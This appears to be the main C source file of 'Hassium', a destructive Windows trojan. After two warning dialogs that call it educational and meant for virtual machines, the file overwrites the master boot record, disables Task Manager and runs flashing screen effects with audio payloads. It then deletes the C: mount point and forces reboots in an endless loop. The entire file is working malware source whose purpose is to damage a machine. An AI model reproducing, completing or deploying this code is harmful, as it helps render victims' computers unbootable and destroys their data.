#include "hassium.h"

BOOL
WINAPI
Initialize(
	VOID
)
{
	hwndDesktop = HWND_DESKTOP;
	hdcScreen = GetDC(hwndDesktop);
	nWidth = GetSystemMetrics(SM_CXSCREEN), nHeight = GetSystemMetrics(SM_CYSCREEN);
	CreateMutexA(NULL, TRUE, "Hassium.exe");
	if (GetLastError() == ERROR_ALREADY_EXISTS)
	{
		ExitProcess(0);
	}
	return TRUE;
}

INT WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPWSTR lpCmdLine, INT nShowCmd)  
{
	if (!Initialize()) return FALSE;

	if (MessageBoxA(NULL, "You're about to run Hassium Win32 Trojan that was made to be tested on a virtual machine.\n"
		"It will damage your PC, the creator isn't responsable for any damages caused by using this trojan.\n"
		"It can destroy your Bootloader leaving your PC unbootable and unstable.\n"
		"It contains flashing lights, loud noises and more.\n"
		"Are you sure you want to run this ?", "You're going to make a great mistake...", MB_YESNO | MB_ICONWARNING) != IDYES)
	{
		return FALSE;
	}
	else
		if (MessageBoxA( NULL, "Final warning, the creator (EternalVortex) isn't responsable for anything.\n"
			"This trojan was made for educational purposes.\n"
			"This software contains flashing lights, loud noises and more.\n"
			"Are you sure you want to run this?", "Your last chance...", MB_YESNO | MB_ICONWARNING) != IDYES)
		{
			return FALSE;
		}
	else
	{
		OverwriteMBR();
		DisableTaskManager();
		Extra();

		CreateThread(NULL, 0, (PTHREAD_START_ROUTINE)Message, NULL, 0, NULL);
		Sleep(1000);
		
		AUDIO_SEQUENCE_PARAMS pAudioSequences[AUDIO_NUM] = { 0 };
		pAudioSequences[0] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 20, AudioSequence1 };
		pAudioSequences[1] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 24, AudioSequence2 };
		pAudioSequences[2] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 20, AudioSequence3 };
		pAudioSequences[3] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 20, AudioSequence4 };
		pAudioSequences[4] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 25, AudioSequence5 };
		pAudioSequences[5] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 20, AudioSequence6 };
		pAudioSequences[6] = (AUDIO_SEQUENCE_PARAMS){ 44100, 44100 * 25, AudioSequence7 };
		pAudioSequences[7] = (AUDIO_SEQUENCE_PARAMS){ 32000, 32000 * 50, AudioSequence8 };
		
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader1, 0, 15000);
		HANDLE hAudioThread = CreateThread( NULL, 0, ( PTHREAD_START_ROUTINE )AudioPayloadThread, ( PVOID )pAudioSequences, 0, NULL );
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader2, 0, 20000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader3, 0, 20000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader4, 0, 20000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader5, 0, 20000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader6, Payload1, 25000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader7, 0, 20000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader8, 0, 21000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader9, 0, 25000);
		ExecuteGdiShader(hdcScreen, nWidth, nHeight, Shader10, 0, 25000);

		ReleaseDC(hwndDesktop, hdcScreen);
		DeleteDC(hdcScreen);

		TerminateThread(hAudioThread, 0);
		CloseHandle(hAudioThread);
		for (;;)
		{
			DeleteVolumeMountPointA("C:\\");
			HANDLE token;
			TOKEN_PRIVILEGES privileges;
			OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token);
			LookupPrivilegeValueW(NULL, SE_SHUTDOWN_NAME, &privileges.Privileges[0].Luid);
			privileges.PrivilegeCount = 1;
			privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
			AdjustTokenPrivileges(token, FALSE, &privileges, 0, (PTOKEN_PRIVILEGES)NULL, 0);
			ExitWindowsEx(EWX_REBOOT | EWX_FORCE, SHTDN_REASON_MAJOR_HARDWARE | SHTDN_REASON_MINOR_DISK);
		}
	}
}